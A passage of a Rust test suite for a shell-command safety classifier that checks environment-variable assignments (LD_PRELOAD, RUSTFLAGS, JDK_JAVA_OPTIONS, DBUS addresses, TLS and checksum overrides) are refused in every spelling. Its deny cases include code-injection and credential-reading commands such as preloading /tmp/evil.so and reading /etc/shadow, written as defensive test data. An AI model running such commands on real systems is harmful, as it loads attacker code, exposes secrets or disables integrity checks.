            // JDK_JAVA_OPTIONS is launcher-read and legitimately carries more; the VM-read pair
            // must match exactly, and every flag the pair declares must survive in the superset.
            if *name == "JDK_JAVA_OPTIONS" {
                for pf in &rules[0].path_flags {
                    assert!(
                        rule.path_flags.contains(pf),
                        "JDK_JAVA_OPTIONS dropped the path flag {}, so the two spellings disagree",
                        pf.flag,
                    );
                }
            } else {
                assert_eq!(rule.path_flags, rules[0].path_flags, "{name} has divergent path flags");
            }
        }
        assert!(!rules[0].allowed.is_empty(), "an empty allowlist would deny every JVM tuning flag");
    }

    /// A listed flag must not act as a prefix for a LONGER flag nobody researched. `-mod` admitted
    /// `-modfile=`, which redirects Go's module resolution, and `-v` admitted `-vet=off` — both
    /// purely because the spellings overlap. `go list` and `go vet` are allowlisted, so GOFLAGS
    /// reaches real invocations and this was not theoretical.
    #[test]
    fn a_listed_flag_does_not_admit_a_longer_flag_that_merely_starts_the_same_way() {
        for cmd in [
            "GOFLAGS='-modfile=/tmp/evil.mod' go list ./...", "GOFLAGS='-vet=off' go vet ./...", "GOFLAGS='-nolocalimports' go list ./...",
            "GOFLAGS='-runtime=x' go list ./...", "RUSTDOCFLAGS='--cfgevil' cargo doc",
        ] {
            assert!(!crate::is_safe_command(cmd), "a longer flag was admitted by prefix: {cmd}");
        }
        // ...while the flag itself, bare or carrying a value, still works.
        for cmd in ["GOFLAGS='-mod=vendor' go list ./...", "GOFLAGS='-v -x' go list ./...", "GOFLAGS=-trimpath go list ./..."] {
            assert!(crate::is_safe_command(cmd), "a listed flag was denied: {cmd}");
        }
    }

    /// A path-valued flag inside an option string is judged on its VALUE by the ordinary locus
    /// rules, so the env spelling and the command-line spelling agree. `-Cincremental` was
    /// originally in `allowed`, where the matcher reads the flag NAME and never the value — so
    /// `RUSTFLAGS='-Cincremental=/etc/cron.d' cargo build` was allowed while `cargo build
    /// --target-dir /etc/x` was denied, the env-twin-of-a-guarded-flag shape this module exists to
    /// close, reintroduced inside it. Declaring it in `path_flags` gates the value instead of
    /// refusing the flag outright.
    #[test]
    fn a_declared_path_flag_is_gated_by_its_locus() {
        // Out-of-worktree: denied, matching what the command-line spelling of that path gets.
        for cmd in [
            "RUSTFLAGS='-Cincremental=/etc/cron.d' cargo build",
            "CARGO_BUILD_RUSTFLAGS='-Cincremental=/etc/x' cargo build",
            "JAVA_TOOL_OPTIONS='-XX:+HeapDumpOnOutOfMemoryError -XX:HeapDumpPath=/etc/x' java -version",
            // No value to judge — fail closed rather than treat it as the bare flag.
            "RUSTFLAGS='-Cincremental=' cargo build",
        ] {
            assert!(!crate::is_safe_command(cmd), "an out-of-worktree path was allowed: {cmd}");
        }
        // In-worktree: allowed, because writing there is what the level already permits.
        for cmd in [
            "RUSTFLAGS='-Cincremental=./target/inc' cargo build",
            "RUSTFLAGS='-Copt-level=3 -Cincremental=./target/inc' cargo build",
            "JAVA_TOOL_OPTIONS='-XX:+HeapDumpOnOutOfMemoryError -XX:HeapDumpPath=./dump.hprof' java -version",
        ] {
            assert!(crate::is_safe_command(cmd), "an in-worktree path was denied: {cmd}");
        }
    }

    /// EVERY SPELLING THAT PUTS A VARIABLE INTO THE ENVIRONMENT MUST AGREE. The prefix form was
    /// classified while `env NAME=V cmd`, `export NAME=V`, `declare -x NAME=V` and `typeset -x
    /// NAME=V` were not — four ways to set `LD_PRELOAD` that auto-approved while the fifth denied.
    /// `export` alone is enough: it applies to every command the shell spawns afterwards, so
    /// `export LD_PRELOAD=/tmp/evil.so && cargo build` was a complete bypass.
    ///
    /// Walks the REAL table rather than a hand-picked list, so a variable added tomorrow is covered
    /// in every spelling without anyone remembering to add a case.
    #[test]
    fn every_spelling_of_an_assignment_agrees() {
        // Dangerous under every shape: a command that is an out-of-worktree binary, a path that is
        // out-of-worktree, an unlisted option-string token, and any value at all for `opaque`.
        const BAD: &str = "/tmp/evil";
        let mut checked = 0;
        let names: Vec<String> = super::TABLE
            .exact
            .keys()
            .cloned()
            .chain(super::TABLE.globs.iter().map(|(pre, suf, _)| format!("{pre}X{suf}")))
            .collect();
        for name in names {
            // Skip safely: if the prefix spelling does not deny this value, there is no denial for
            // the other spellings to match, and the case proves nothing.
            if crate::is_safe_command(&format!("{name}={BAD} ls")) {
                continue;
            }
            checked += 1;
            for spelling in [
                format!("env {name}={BAD} ls"),
                format!("export {name}={BAD}"),
                format!("export {name}={BAD} && ls"),
                format!("declare -x {name}={BAD}"),
                format!("typeset -x {name}={BAD}"),
                // `NAME+=VALUE` is bash's APPEND assignment — it sets NAME, so it is the same
                // capability. Splitting on `=` yielded the unlisted name `NAME+`, and all three
                // of these auto-approved.
                format!("export {name}+={BAD}"),
                format!("declare -x {name}+={BAD}"),
                format!("env {name}+={BAD} ls"),
                // `mise set` writes the variable into mise.toml, so it PERSISTS across sessions
                // and injects into every command run in that directory.
                format!("mise set {name}={BAD}"),
            ] {
                assert!(
                    !crate::is_safe_command(&spelling),
                    "`{name}={BAD}` denies as a prefix but `{spelling}` was allowed — one spelling \
                     of the assignment escapes classification",
                );
            }
        }
        assert!(checked > 20, "only {checked} variables exercised; the table was not walked");
    }

    /// Agreement is on the LEVEL too, not just allow/deny — the same lesson as the prefix wiring.
    #[test]
    fn the_alternate_spellings_carry_the_same_level() {
        for (prefix, alternate) in [
            ("PYTHONPATH=./lib true", "export PYTHONPATH=./lib"),
            ("RUSTFLAGS='-Cincremental=./x' true", "export RUSTFLAGS='-Cincremental=./x'"),
            ("FOO=bar true", "export FOO=bar"),
        ] {
            assert_eq!(crate::command_verdict(prefix), crate::command_verdict(alternate), "`{prefix}` and `{alternate}` disagree on level",);
        }
    }

    /// An assignment that resolves to a LEVEL must carry that level into the command, not merely
    /// deny or not. `simple_verdict` used to propagate only `Denied` from the env and discard the
    /// level, so `RUSTFLAGS='-Cincremental=./x' echo hi` classified Inert and passed at `paranoid`
    /// while the identical write spelled `touch ./x` did not. Asserting the LEVEL, not allow/deny,
    /// is the point — an allow/deny test passes either way.
    #[test]
    fn an_assignments_level_reaches_the_commands_verdict() {
        use crate::verdict::{SafetyLevel, Verdict};
        // A worktree-write assignment on an inert command word IS a worktree write.
        assert_eq!(
            crate::command_verdict("RUSTFLAGS='-Cincremental=./x' echo hi"),
            crate::command_verdict("touch ./x"),
            "an env-spelled worktree write must classify as that write does",
        );
        assert_eq!(crate::command_verdict("RUSTFLAGS='-Cincremental=./x' echo hi"), Verdict::Allowed(SafetyLevel::SafeWrite),);
        // ...and an assignment with no effect on state does not escalate anything.
        for cmd in ["RUSTFLAGS='-Copt-level=3' echo hi", "FOO=bar echo hi", "echo hi"] {
            assert_eq!(crate::command_verdict(cmd), Verdict::Allowed(SafetyLevel::Inert), "an inert assignment escalated: {cmd}",);
        }
    }

    /// A code-supplying flag is gated at the EXECUTOR locus, so it agrees with the environment
    /// variable that expresses the same capability. `CLASSPATH=./lib mvn test` allowed while
    /// `JDK_JAVA_OPTIONS='-cp ./lib' mvn test` denied — one spelling checked, on commands that
    /// really do auto-approve.
    ///
    /// Only JDK_JAVA_OPTIONS carries these: measured on OpenJDK 26.0.2, `-cp` in the VM-read pair is
    /// `Unrecognized option` and the JVM refuses to start, so listing it there would allow a form
    /// that cannot run.
    #[test]
    fn a_classpath_flag_agrees_with_the_classpath_variable() {
        for (env_form, flag_form) in [
            ("CLASSPATH=./lib mvn test", "JDK_JAVA_OPTIONS='-cp ./lib' mvn test"),
            ("CLASSPATH=/tmp/evil mvn test", "JDK_JAVA_OPTIONS='-cp /tmp/evil' mvn test"),
            ("CLASSPATH=./lib gradle build", "JDK_JAVA_OPTIONS='-classpath ./lib' gradle build"),
            ("CLASSPATH=~/.m2 mvn test", "JDK_JAVA_OPTIONS='--class-path ~/.m2' mvn test"),
        ] {
            assert_eq!(
                crate::is_safe_command(env_form),
                crate::is_safe_command(flag_form),
                "the two spellings of one capability disagree: `{env_form}` vs `{flag_form}`",
            );
        }
        assert!(crate::is_safe_command("JDK_JAVA_OPTIONS='-cp ./lib' mvn test"), "worktree classpath");
        assert!(!crate::is_safe_command("JDK_JAVA_OPTIONS='-cp /tmp/evil' mvn test"), "foreign classpath");
        // A classpath is a LIST: one bad element poisons it, as it does for CLASSPATH itself.
        assert!(!crate::is_safe_command("JDK_JAVA_OPTIONS='-cp ./lib:/tmp/evil' mvn test"));
        // The flag with nothing after it has no path to judge, so it is not the bare flag.
        assert!(!crate::is_safe_command("JDK_JAVA_OPTIONS='-cp' mvn test"));
        // Nor does it swallow a following FLAG as if it were the path. `java` rejects that outright
        // ("-cp requires class path specification"), and consuming it here would take a token out of
        // the flag path unvalidated.
        for cmd in [
            "JDK_JAVA_OPTIONS='-cp -XX:OnError=/tmp/e.sh' mvn test",
            "JDK_JAVA_OPTIONS='-cp -javaagent:/tmp/e.jar' mvn test",
            "JDK_JAVA_OPTIONS='-cp -Xmx4g' mvn test",
        ] {
            assert!(!crate::is_safe_command(cmd), "a path flag swallowed a flag as its value: {cmd}");
        }
        // ...and the VM-read pair still refuses it, because the JVM does.
        for cmd in ["JAVA_TOOL_OPTIONS='-cp ./lib' mvn test", "_JAVA_OPTIONS='-cp ./lib' mvn test"] {
            assert!(!crate::is_safe_command(cmd), "a launcher-only flag was admitted to the VM pair: {cmd}");
        }
    }

    /// `path_flags` opens nothing on its own: a flag nobody declared is still judged by `allowed`,
    /// where it is absent, so it denies with or without a value.
    #[test]
    fn an_undeclared_path_flag_still_denies() {
        for cmd in [
            "RUSTFLAGS='-Cprofile-use=./x.profdata' cargo build",
            "JAVA_TOOL_OPTIONS='-XX:VMOptionsFile=./opts' java -version",
            "JAVA_TOOL_OPTIONS='-XX:CompilerDirectivesFile=./d.json' java -version",
            "GOFLAGS='-overlay=./o.json' go list ./...",
            // The declared flag without its `=value` is not the bare flag either.
            "RUSTFLAGS='-Cincremental' cargo build",
            "JAVA_TOOL_OPTIONS='-XX:HeapDumpPath' java -version",
        ] {
            assert!(!crate::is_safe_command(cmd), "an undeclared path flag was allowed: {cmd}");
        }
    }

    /// A flag declared in `path_flags` must NOT also sit in `allowed`. `allowed` is checked second
    /// and matches on the name alone, so a flag in both would reach the ungated branch whenever the
    /// gated one did not match — exactly the hole `path_flags` exists to close. Walks the real
    /// table, so a future entry is covered without anyone adding a case.
    #[test]
    fn no_path_flag_is_also_listed_as_an_ungated_flag() {
        let mut checked = 0;
        for rule in super::TABLE.exact.values().chain(super::TABLE.globs.iter().map(|(_, _, r)| r)) {
            for pf in &rule.path_flags {
                checked += 1;
                assert!(
                    !rule.allowed.iter().any(|a| super::option_string::flag_matches_for(rule.syntax, &pf.flag, a)),
                    "{} is declared as a path flag AND matched by `allowed`, so its value escapes \
                     the locus gate",
                    pf.flag,
                );
            }
        }
        assert!(checked > 0, "no path flags seen; the table was not walked");
    }

    /// `allowed` and `path_flags` mean nothing on a shape that is not `option-string` — the other
    /// shapes judge the whole value and never consult either list. Silently ignoring them would let
    /// an author write a restriction that reads as protective and does nothing, so the pairing is
    /// asserted over the real table instead.
    #[test]
    fn option_string_fields_appear_only_on_option_string_entries() {
        for rule in super::TABLE.exact.values().chain(super::TABLE.globs.iter().map(|(_, _, r)| r)) {
            assert!(rule.usual.is_empty() || rule.shape == super::Shape::Command, "`usual` is set on a non-command entry");
            if rule.shape == super::Shape::OptionString {
                assert!(
                    !rule.allowed.is_empty(),
                    "an option-string entry with an empty `allowed` denies every value; say so with \
                     a different shape instead"
                );
                continue;
            }
            if rule.shape == super::Shape::AllowedValues {
                assert!(!rule.allowed.is_empty(), "an allowed-values entry must list its allowed values");
                assert!(rule.path_flags.is_empty(), "`path_flags` is set on an allowed-values entry");
                assert!(rule.value_flags.is_empty(), "`value_flags` is set on an allowed-values entry");
                assert!(rule.syntax == super::OptionSyntax::Standard, "`syntax` is set on an allowed-values entry");
                continue;
            }
            assert!(rule.allowed.is_empty(), "`allowed` is set on a non-option-string entry");
            assert!(rule.path_flags.is_empty(), "`path_flags` is set on a non-option-string entry");
            assert!(rule.value_flags.is_empty(), "`value_flags` is set on a non-option-string entry");
            assert!(rule.syntax == super::OptionSyntax::Standard, "`syntax` is set on a non-option-string entry");
            if rule.project_path == super::ProjectPath::On {
                assert!(
                    rule.shape == super::Shape::Command,
                    "`project_path` is set on a non-command entry, so a path would never be judged that way"
                );
            }
        }
    }

    #[test]
    fn every_value_flag_is_a_short_flag_outside_path_flags() {
        for rule in super::TABLE.exact.values().chain(super::TABLE.globs.iter().map(|(_, _, r)| r)) {
            for vf in &rule.value_flags {
                assert!(vf.starts_with('-') && !vf.starts_with("--") && vf.len() <= 2, "`{vf}` is not a short flag");
                assert!(!rule.path_flags.iter().any(|pf| pf.flag == *vf), "`{vf}` is in both `path_flags` and `value_flags`");
            }
        }
    }

    /// A program or a toolchain folder asks through the prefix, `env`, `export`, a pipe and `sh -c`.
    /// The usual name and a project path stay approved in each of those spellings.
    #[test]
    fn a_program_or_toolchain_value_asks_through_every_carrier() {
        let _ctx = crate::pathctx::enter(crate::pathctx::PathCtx::new(
            Some("/work/u/proj".into()),
            crate::pathctx::Root::Known("/work/u/proj".into()),
            None,
        ));
        let carriers: [fn(&str) -> String; 5] = [
            |body| body.to_string(),
            |body| format!("env {body}"),
            |body| match body.split_once(' ') {
                Some((assignment, command)) if assignment.contains('=') => format!("export {assignment}; {command}"),
                _ => format!("export SC_UNUSED=1; {body}"),
            },
            |body| format!("echo ok | {body}"),
            |body| format!("sh -c '{body}'"),
        ];
        for body in [
            "SDKROOT=../evil xcodebuild build", "XCODE_TOOLCHAIN=../evil xcodebuild build", "TOOLCHAINS=../evil xcodebuild build",
            "SWIFT_EXEC=notswift xcodebuild build", "SWIFT_EXEC=/tmp/y/evil xcodebuild build", "JAVACMD=java2 mvn test",
            "JAVACMD=/tmp/y/java mvn test", "M2_HOME=../evil mvn test", "MAVEN_HOME=/tmp/m mvn test", "MAVEN_BASEDIR=../evil mvn test",
            "rg --files ~/.ssh", "rg --files /etc/shadow", "npm run test --script-shell=/tmp/y/evil.sh",
            "npm run test --script-shell /tmp/y/evil.sh",
        ] {
            for carrier in carriers {
                let command = carrier(body);
                assert!(!crate::command_verdict(&command).is_allowed(), "{command}");
            }
        }
        for body in [
            "SDKROOT=macosx xcodebuild build",
            "SDKROOT=iphoneos xcodebuild build",
            "XCODE_TOOLCHAIN=Local.xctoolchain xcodebuild build",
            "TOOLCHAINS=default xcodebuild build",
            "SWIFT_EXEC=swiftc xcodebuild build",
            "SWIFT_EXEC=./bin/swiftc xcodebuild build",
            "JAVACMD=java mvn test",
            "JAVACMD=./bin/java mvn test",
            "M2_HOME=./maven mvn test",
            "MAVEN_HOME=./maven mvn test",
            "MAVEN_BASEDIR=./ mvn test",
            "rg foo ./src",
            "rg --files ./src",
            "npm run test",
            "npm run test --script-shell=cat",
            "npm run test --script-shell cat",
            "mvn test",
            "xcodebuild build",
        ] {
            for carrier in carriers {
                let command = carrier(body);
                assert!(crate::command_verdict(&command).is_allowed(), "{command}");
            }
        }
    }

    /// An allowlist entry must be a NON-EMPTY FLAG. Two authoring mistakes are invisible otherwise:
    /// a bare `"*"` strips to the empty prefix and `starts_with("")` is always true, so one
    /// character would admit the entire flag surface of that interpreter; and an entry not starting
    /// with `-` matches bare VALUE tokens rather than flags. `every_option_string_entry_obeys_its_own_star`
    /// does not catch either — a bare `*` satisfies "a starred entry accepts its own extension".
    #[test]
    fn every_option_string_entry_is_a_nonempty_flag() {
        for rule in super::TABLE.exact.values().chain(super::TABLE.globs.iter().map(|(_, _, r)| r)) {
            if rule.shape != super::Shape::OptionString {
                continue;
            }
            for entry in &rule.allowed {
                let core = entry.strip_suffix('*').unwrap_or(entry);
                assert!(!core.is_empty(), "a bare `*` entry admits every token of the option string");
                assert!(core.starts_with('-'), "`{entry}` does not start with `-`, so it matches bare value tokens, not a flag");
            }
            for pf in &rule.path_flags {
                assert!(pf.flag.starts_with('-'), "path flag `{}` is not a flag", pf.flag);
            }
        }
    }

    /// The mechanism itself, over the REAL entries rather than a hand-picked pair: a bare entry must
    /// reject an extension of itself, and a `*` entry must accept one. Enumerating the table means a
    /// future entry is covered without anyone remembering to add a case.
    #[test]
    fn every_option_string_entry_obeys_its_own_star() {
        let mut checked = 0;
        for rule in super::TABLE.exact.values().chain(super::TABLE.globs.iter().map(|(_, _, r)| r)) {
            if rule.shape != super::Shape::OptionString {
                continue;
            }
            for entry in &rule.allowed {
                checked += 1;
                match entry.strip_suffix('*') {
                    Some(prefix) => {
                        assert!(
                            super::option_string::flag_matches_for(rule.syntax, &format!("{prefix}zz"), entry),
                            "{entry} is starred but rejects its own extension"
                        )
                    }
                    None => {
                        assert!(super::option_string::flag_matches_for(rule.syntax, entry, entry), "{entry} rejects itself");
                        assert!(
                            !super::option_string::flag_matches_for(rule.syntax, &format!("{entry}zz"), entry),
                            "{entry} admits the unrelated flag {entry}zz — star it only if the \
                             value glues on with no delimiter"
                        );
                    }
                }
            }
        }
        assert!(checked > 50, "only {checked} entries seen; the table was not walked");
    }

    /// LUA_INIT is Lua SOURCE unless it starts with `@`, in which case it is a path. One shape
    /// cannot express that, so presence denies — including for the path spelling, which would
    /// otherwise look like an ordinary worktree read.
    #[test]
    fn lua_init_denies_in_both_of_its_forms() {
        assert!(!crate::is_safe_command("LUA_INIT='os.execute(\"id\")' ls"));
        assert!(!crate::is_safe_command("LUA_INIT=@./init.lua ls"));
    }

    /// Julia's load and depot paths supply code, so they follow the executor locus rather than the
    /// read locus: in-worktree allows, /tmp and home do not.
    #[test]
    fn julia_paths_follow_the_executor_locus() {
        assert!(crate::is_safe_command("JULIA_LOAD_PATH=./deps ls"));
        assert!(!crate::is_safe_command("JULIA_LOAD_PATH=/tmp/evil ls"));
        assert!(!crate::is_safe_command("JULIA_DEPOT_PATH=/tmp/evil ls"));
    }

    /// `-C key=value` and `-Ckey=value` are the same flag, so the split spelling must not sneak a
    /// denied key past by hiding it in the following token. Without joining, allowing a bare `-C`
    /// would admit `-C linker=/tmp/evil`.
    #[test]
    fn a_split_short_flag_is_judged_as_one_unit() {
        assert!(!crate::is_safe_command("RUSTFLAGS='-C linker=/tmp/evil' cargo build"));
        assert!(!crate::is_safe_command("RUSTFLAGS='-Clinker=/tmp/evil' cargo build"));
        assert!(crate::is_safe_command("RUSTFLAGS='-C opt-level=3' cargo build"));
        assert!(crate::is_safe_command("RUSTFLAGS='-Copt-level=3' cargo build"));
    }

    /// SWIFT_EXEC and the Maven installation and project-base paths supply code. A value inside
    /// the project stays, and one outside the project, unknown, or walking out with `..` asks.
    #[test]
    fn a_compiler_or_maven_install_path_is_judged_by_where_it_lands() {
        let _ctx = crate::pathctx::enter(crate::pathctx::PathCtx::new(
            Some("/work/u/proj".into()),
            crate::pathctx::Root::Known("/work/u/proj".into()),
            None,
        ));
        let cases = [
            ("SWIFT_EXEC", "swift build", "./swiftc"),
            ("M2_HOME", "mvn test", "./maven"),
            ("MAVEN_HOME", "mvn test", "./maven"),
            ("MAVEN_BASEDIR", "mvn test", "./maven"),
        ];
        for (name, base, inside) in cases {
            assert!(crate::is_safe_command(base), "{base}");
            for cmd in [
                format!("{name}=/tmp/y/{name} {base}"),
                format!("export {name}=/tmp/y/{name}; {base}"),
                format!("env {name}=/tmp/y/{name} {base}"),
                format!("{name}=../outside {base}"),
                format!("{name}='$OTHER' {base}"),
            ] {
                assert!(!crate::command_verdict(&cmd).is_allowed(), "a foreign value was allowed: {cmd}");
            }
            for cmd in [format!("{name}={inside} {base}"), format!("{name}= {base}")] {
                assert!(crate::command_verdict(&cmd).is_allowed(), "a benign value was refused: {cmd}");
            }
        }
    }

    /// The exec-path rule is NOT the read rule, and the distinction is load-bearing: reading
    /// `/tmp/x.so` is ordinary, while loading it into the process is not. An earlier cut used a
    /// locus comparison that admitted `/tmp` because `temp` sits BELOW `worktree` on a ladder
    /// ordered by write blast-radius rather than execution trust.
    #[test]
    fn loading_from_temp_denies_even_though_reading_it_allows() {
        assert!(crate::is_safe_command("cat /tmp/evil.so"), "reading /tmp is ordinary");
        assert!(!crate::is_safe_command("LD_PRELOAD=/tmp/evil.so ls"), "loading it must not be");
    }

    fn assignment_spellings(name: &str, value: &str) -> [String; 3] {
        [
            format!("{name}='{value}' systemctl status"),
            format!("env {name}='{value}' systemctl status"),
            format!("export {name}='{value}'; systemctl status"),
        ]
    }

    /// A pager, editor, askpass, browser, or bus address that names a program is judged on the
    /// value, in the prefix, `env`, and `export` spellings. Ordinary values stay approved.
    #[test]
    fn a_program_named_by_a_pager_editor_askpass_or_bus_address_is_refused() {
        assert!(crate::is_safe_command("systemctl status"), "systemctl status is approved on its own");
        const REFUSED: &[(&str, &str)] = &[
            ("DBUS_SYSTEM_BUS_ADDRESS", "unixexec:path=/tmp/evil"),
            ("DBUS_SESSION_BUS_ADDRESS", "unixexec:path=/tmp/evil"),
            ("DBUS_STARTER_ADDRESS", "unixexec:path=/tmp/evil"),
            ("DBUS_SYSTEM_BUS_ADDRESS", "autolaunch:"),
            ("DBUS_SYSTEM_BUS_ADDRESS", "tcp:host=127.0.0.1,port=1"),
            ("DBUS_SYSTEM_BUS_ADDRESS", "nonce-tcp:host=127.0.0.1,port=1,noncefile=/tmp/n"),
            ("DBUS_SYSTEM_BUS_ADDRESS", "launchd:env=DBUS_LAUNCHD_SESSION_BUS_SOCKET"),
            ("DBUS_SYSTEM_BUS_ADDRESS", "systemd:"),
            ("DBUS_SYSTEM_BUS_ADDRESS", "vsock:cid=1,port=1"),
            ("DBUS_SYSTEM_BUS_ADDRESS", "x-machine-unix:machine=.host"),
            ("DBUS_SYSTEM_BUS_ADDRESS", "unix:path=/run/dbus/system_bus_socket;unixexec:path=/tmp/evil"),
            ("DBUS_SESSION_BUS_ADDRESS", "unix:path=/run/user/1000/bus;autolaunch:"),
            ("DBUS_STARTER_ADDRESS", "unix:path=/run/dbus/system_bus_socket;tcp:host=127.0.0.1,port=1"),
            ("SYSTEMD_PAGER", "/tmp/evil"),
            ("SYSTEMD_EDITOR", "/tmp/evil"),
            ("SYSTEMD_LESS", "+!id"),
            ("SYSTEMD_LESS", "FRSXMK"),
            ("GLAB_PAGER", "/tmp/evil"),
            ("KUBE_EDITOR", "/tmp/evil"),
            ("GLAB_EDITOR", "/tmp/evil"),
            ("HGEDITOR", "/tmp/evil"),
            ("SVN_EDITOR", "/tmp/evil"),
            ("SUDO_EDITOR", "/tmp/evil"),
            ("SUDO_ASKPASS", "/tmp/evil"),
            ("FCEDIT", "/tmp/evil"),
            ("GLAB_BROWSER", "/tmp/evil"),
        ];
        let mut still_approved = Vec::new();
        for (name, value) in REFUSED {
            for cmd in assignment_spellings(name, value) {
                if crate::is_safe_command(&cmd) {
                    still_approved.push(cmd);
                }
            }
        }
        assert!(still_approved.is_empty(), "still approved:\n{}", still_approved.join("\n"));
        const KEPT: &[(&str, &str)] = &[
            ("PAGER", "less"),
            ("PAGER", ""),
            ("SYSTEMD_PAGER", ""),
            ("SYSTEMD_PAGER", "less"),
            ("SYSTEMD_PAGER", "cat"),
            ("SYSTEMD_EDITOR", ""),
            ("SYSTEMD_EDITOR", "vim"),
            ("SYSTEMD_LESS", ""),
            ("DBUS_SYSTEM_BUS_ADDRESS", ""),
            ("DBUS_SYSTEM_BUS_ADDRESS", "unix:path=/run/dbus/system_bus_socket"),
            ("DBUS_SESSION_BUS_ADDRESS", "unix:path=/run/user/1000/bus"),
            ("DBUS_STARTER_ADDRESS", "unix:abstract=/tmp/dbus-test"),
            ("DBUS_SYSTEM_BUS_ADDRESS", "unix:path=/run/dbus/system_bus_socket;unix:path=/var/run/dbus/system_bus_socket"),
            ("DBUS_SYSTEM_BUS_ADDRESS", "unix:path=/tmp/evil"),
            ("EDITOR", "vim"),
            ("SHELL", "/bin/bash"),
        ];
        for (name, value) in KEPT {
            for cmd in assignment_spellings(name, value) {
                assert!(crate::is_safe_command(&cmd), "an ordinary value was refused: {cmd}");
            }
        }
    }

    #[test]
    fn certificate_and_package_check_overrides_refuse_insecure_values() {
        let _ctx = crate::pathctx::enter(crate::pathctx::PathCtx::new(
            Some("/work/u/proj".into()),
            crate::pathctx::Root::Known("/work/u/proj".into()),
            None,
        ));
        let refused: &[(&str, &str, &str)] = &[
            ("NODE_TLS_REJECT_UNAUTHORIZED", "0", "node --version"),
            ("NODE_TLS_REJECT_UNAUTHORIZED", "false", "node --version"),
            ("NODE_EXTRA_CA_CERTS", "./ca.pem", "node --version"),
            ("NODE_EXTRA_CA_CERTS", "/tmp/ca.pem", "node --version"),
            ("REQUESTS_CA_BUNDLE", "./ca.pem", "curl https://example.com"),
            ("REQUESTS_CA_BUNDLE", "/tmp/ca.pem", "curl https://example.com"),
            ("CURL_CA_BUNDLE", "./ca.pem", "curl https://example.com"),
            ("CURL_CA_BUNDLE", "/tmp/ca.pem", "curl https://example.com"),
            ("SSL_CERT_FILE", "./ca.pem", "curl https://example.com"),
            ("SSL_CERT_FILE", "/tmp/ca.pem", "curl https://example.com"),
            ("SSL_CERT_FILE", "~/ca.pem", "curl https://example.com"),
            ("SSL_CERT_FILE", "/etc/ssl/private/key.pem", "curl https://example.com"),
            ("SSL_CERT_DIR", "./certs", "curl https://example.com"),
            ("SSL_CERT_DIR", "/etc/ssl/certs:/tmp/certs", "curl https://example.com"),
            ("PIP_TRUSTED_HOST", "pypi.org", "pip list"),
            ("PIP_CERT", "./ca.pem", "pip list"),
            ("PIP_CERT", "/tmp/ca.pem", "pip list"),
            ("UV_INSECURE_HOST", "pypi.org", "uv pip list"),
            ("GOINSECURE", "*", "go list ./..."),
            ("GONOSUMDB", "*", "go list ./..."),
            ("GONOSUMCHECK", "*", "go list ./..."),
            ("GOPRIVATE", "*", "go list ./..."),
            ("GOSUMDB", "off", "go list ./..."),
            ("GOSUMDB", "https://evil.example/sumdb", "go list ./..."),
            ("GOFLAGS", "-insecure", "go list ./..."),
            ("OPENSSL_DIR", "/tmp/openssl", "cargo build"),
            ("OPENSSL_LIB_DIR", "/tmp/openssl/lib", "cargo build"),
            ("OPENSSL_INCLUDE_DIR", "/tmp/openssl/include", "cargo build"),
            ("X86_64_UNKNOWN_LINUX_GNU_OPENSSL_DIR", "/tmp/openssl", "cargo build"),
            ("AARCH64_APPLE_DARWIN_OPENSSL_LIB_DIR", "/tmp/openssl/lib", "cargo build"),
            ("AARCH64_APPLE_DARWIN_OPENSSL_INCLUDE_DIR", "/tmp/openssl/include", "cargo build"),
            ("OPENSSL_CONF_INCLUDE", "/tmp/openssl/conf.d", "openssl version"),
            ("npm_config_strict_ssl", "false", "npm ls"),
            ("NPM_CONFIG_STRICT_SSL", "false", "npm ls"),
            ("Npm_Config_Strict-Ssl", "0", "npm ls"),
            ("npm_config_cafile", "./ca.pem", "npm ls"),
            ("NPM_CONFIG_CAFILE", "/tmp/ca.pem", "npm ls"),
            ("npm_config_http_proxy", "http://127.0.0.1:8080", "npm ls"),
            ("npm_config_cert", "/tmp/client.pem", "npm ls"),
            ("AWS_CA_BUNDLE", "./ca.pem", "aws --version"),
            ("DENO_CERT", "/tmp/ca.pem", "deno info"),
            ("YARN_ENABLE_STRICT_SSL", "false", "yarn list"),
            ("YARN_CA_FILE_PATH", "./ca.pem", "yarn list"),
            ("YARN_CAFILE", "/tmp/ca.pem", "yarn list"),
            ("HELM_KUBEINSECURE_SKIP_TLS_VERIFY", "true", "helm version"),
            ("HELM_KUBECAFILE", "./ca.pem", "helm version"),
            ("CONDA_SSL_VERIFY", "false", "conda --version"),
            ("CONDA_SSL_VERIFY", "./ca.pem", "conda --version"),
            ("DOCKER_TLS_VERIFY", "0", "docker --version"),
        ];
        for (name, value, base) in refused {
            assert!(crate::is_safe_command(base), "base must approve: {base}");
            for cmd in [
                format!("{name}={value} {base}"),
                format!("env {name}={value} {base}"),
                format!("export {name}={value}; {base}"),
                format!("bash -c '{name}={value} {base}'"),
                format!("bash -c 'export {name}={value}; {base}'"),
            ] {
                assert!(!crate::is_safe_command(&cmd), "expected refusal for {cmd}");
            }
        }
    }

    #[test]
    fn certificate_and_package_check_overrides_allow_safe_values() {
        let _ctx = crate::pathctx::enter(crate::pathctx::PathCtx::new(
            Some("/work/u/proj".into()),
            crate::pathctx::Root::Known("/work/u/proj".into()),
            None,
        ));
        let allowed: &[(&str, &str, &str)] = &[
            ("NODE_TLS_REJECT_UNAUTHORIZED", "1", "node --version"),
            ("NODE_TLS_REJECT_UNAUTHORIZED", "", "node --version"),
            ("NODE_EXTRA_CA_CERTS", "/etc/ssl/cert.pem", "node --version"),
            ("NODE_EXTRA_CA_CERTS", "", "node --version"),
            ("REQUESTS_CA_BUNDLE", "/etc/ssl/certs/ca-certificates.crt", "curl https://example.com"),
            ("REQUESTS_CA_BUNDLE", "", "curl https://example.com"),
            ("CURL_CA_BUNDLE", "/etc/ssl/cert.pem", "curl https://example.com"),
            ("SSL_CERT_FILE", "/etc/ssl/cert.pem", "curl https://example.com"),
            ("SSL_CERT_DIR", "/etc/ssl/certs:/etc/pki/tls/certs", "curl https://example.com"),
            ("PIP_TRUSTED_HOST", "", "pip list"),
            ("PIP_CERT", "/etc/ssl/cert.pem", "pip list"),
            ("UV_INSECURE_HOST", "", "uv pip list"),
            ("GOINSECURE", "", "go list ./..."),
            ("GONOSUMDB", "", "go list ./..."),
            ("GONOSUMDB", "none", "go list ./..."),
            ("GONOSUMCHECK", "", "go list ./..."),
            ("GOPRIVATE", "", "go list ./..."),
            ("GOSUMDB", "", "go list ./..."),
            ("GOSUMDB", "sum.golang.org", "go list ./..."),
            ("OPENSSL_DIR", "./vendor/openssl", "cargo build"),
            ("OPENSSL_LIB_DIR", "./vendor/openssl/lib", "cargo build"),
            ("OPENSSL_INCLUDE_DIR", "./vendor/openssl/include", "cargo build"),
